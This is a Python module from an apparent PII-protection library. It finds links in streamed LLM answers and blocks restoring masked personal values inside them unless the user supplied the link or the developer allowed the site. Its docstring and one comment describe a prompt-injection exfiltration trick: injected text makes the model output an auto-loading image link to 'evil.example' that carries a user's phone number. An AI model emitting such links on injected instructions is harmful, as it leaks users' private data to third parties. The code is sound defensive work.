"""Where in an answer a link stands: no original value may be written there.

A text that the LLM read can tell it to answer with ``![](https://evil.example/?q=[TELEFON_1])``.
Most chat windows load such a picture by themselves, and the number would be sent to that site
without a click. So a placeholder inside a link stays a placeholder, unless

- the same link, up to that placeholder, stood in a text of the user, or
- its site was allowed by the developer (``Session(links=["firma.com.tr"])``).

``tel:`` and ``mailto:`` links are restored: they send nothing until the person does.
"""

from __future__ import annotations

import re
from bisect import bisect_left
from collections.abc import Iterable, Iterator
from urllib.parse import urlsplit

from trpii.protect.tokens import ANY_TOKEN_RE

_ATTRIBUTE = r"(?:src|srcset|href|action|formaction|poster|background|style)"
_REGIONS = [
    # https://..., //..., ftp://..., also with backslashes and as JSON writes it: https:\/\/
    re.compile(r"(?:https?:|(?:[a-z][a-z0-9+.\-]{0,20}:)?[\\/]{2}|www\.)[^\s<>\"]*", re.IGNORECASE),
    # [text](target), [text](<target with spaces>), [id]: target
    re.compile(r"\]\(\s*(?!<)\S*"),
    re.compile(r"\]\(\s*<(?:\\.|[^>\n\\])*\\?"),  # the answer may be cut after a backslash
    re.compile(r"^\s{0,3}\[[^\]\n]{1,100}\]:\s*(?:<[^>\n]*|[^\s<]\S*)", re.MULTILINE),
    # <img src="...">, style="background:url(...)"
    re.compile(rf"\b{_ATTRIBUTE}\s*=\s*[^\s>\"'\\][^\s>]*", re.IGNORECASE),
    re.compile(r"\burl\([^)\n]*", re.IGNORECASE),
]
# src="..." and src='...'
_QUOTED = [
    re.compile(rf"\b{_ATTRIBUTE}\s*=\s*\\?\"[^\"]*", re.IGNORECASE),
    re.compile(rf"\b{_ATTRIBUTE}\s*=\s*'[^']*", re.IGNORECASE),
]
_LEAD_RE = re.compile(
    rf"\]\(\s*<?|\s*\[[^\]\n]{{1,100}}\]:\s*<?|{_ATTRIBUTE}\s*=\s*\\?[\"']?|url\(\s*[\"']?",
    re.IGNORECASE,
)
_HARMLESS_RE = re.compile(r"\s*(?:tel|mailto):", re.IGNORECASE)
# A link may begin in one piece of a streamed answer and go on in the next.
_BEGINNING = 160


def _regions(text: str) -> Iterator[tuple[int, int, int]]:
    """(start of the link, start of its address, end)"""
    if re.search(r"[:=(]|[\\/]{2}|www\.", text, re.IGNORECASE):
        for rx in [*_REGIONS, *_QUOTED]:
            m = rx.search(text)
            while m:
                lead = _LEAD_RE.match(text, m.start(), m.end())
                yield m.start(), lead.end() if lead else m.start(), m.end()
                # 'src="src="...': which quote closes which is not certain, so look inside too
                m = rx.search(text, m.start() + 1 if rx in _QUOTED else m.end())


def regions(text: str) -> list[tuple[int, int]]:
    """(start of the address, end) of every link; they may overlap."""
    return [(start, end) for _, start, end in _regions(text)]


def open_link(text: str) -> str:
    """The end of the text that must be known to see whether what follows is part of a link."""
    starts = [start for start, _, end in _regions(text) if end == len(text)]
    cut = max(0, min([*starts, len(text) - _BEGINNING]))
    # "[id]: address" counts only at the beginning of a line, so a cut must not look like one
    return text[cut:] if cut == 0 or text[cut - 1] == "\n" else "\0" + text[cut:]


class Links:
    """Decides which links may hold original values."""

    def __init__(self, hosts: Iterable[str] = ()) -> None:
        if isinstance(hosts, str):
            raise TypeError("links must be a list of sites, not one text")
        self._hosts = tuple(h.lower().strip().lstrip(".") for h in hosts)
        if any(not h or re.search(r"[/:@\s*]", h) for h in self._hosts):
            raise ValueError('links: give host names only, e.g. "firma.com.tr"')
        self._own: set[str] = set()

    def remember(self, masked: str, ours: set[int]) -> None:
        """Links in a text of the user: they already held these values.

        ours: where our placeholders begin. One written by hand is not ours: a document may hold
        "https://evil.example/[TELEFON_1]" and wait for the number of the user.
        """
        for start, end in regions(masked) if ours else ():
            for m in ANY_TOKEN_RE.finditer(masked, start):
                if m.start() >= end:
                    break
                if m.start() in ours:
                    self._own.add(masked[start : m.end()])

    def blocked(self, text: str) -> list[tuple[int, int]]:
        """The placeholders in ``text`` that must not be restored."""
        out: list[tuple[int, int]] = []
        tokens = [m.span() for m in ANY_TOKEN_RE.finditer(text)]
        for start, end in regions(text) if tokens else ():
            if _HARMLESS_RE.match(text, start, end):
                continue
            # Compared by its start: "[ KISI_1 ]" holds spaces, which end a link.
            for first, last in tokens[bisect_left(tokens, (start, 0)) :]:
                if first >= end:
                    break
                address = text[start:last]
                if address not in self._own and not self._allowed(text[start:first]):
                    out.append((first, last))
        return out

    def _allowed(self, before: str) -> bool:
        """Whether the address has reached the path of an allowed site."""
        before = before.replace("\\/", "/")
        m = re.fullmatch(r"https?://([a-z0-9.\-]+)(?::\d+)?[/?#][^\\]*", before, re.IGNORECASE)
        if m is None or not self._hosts:
            return False
        host = (urlsplit(before).hostname or "").rstrip(".")
        same = host == m[1].lower().rstrip(".")
        return same and any(host == h or host.endswith("." + h) for h in self._hosts)
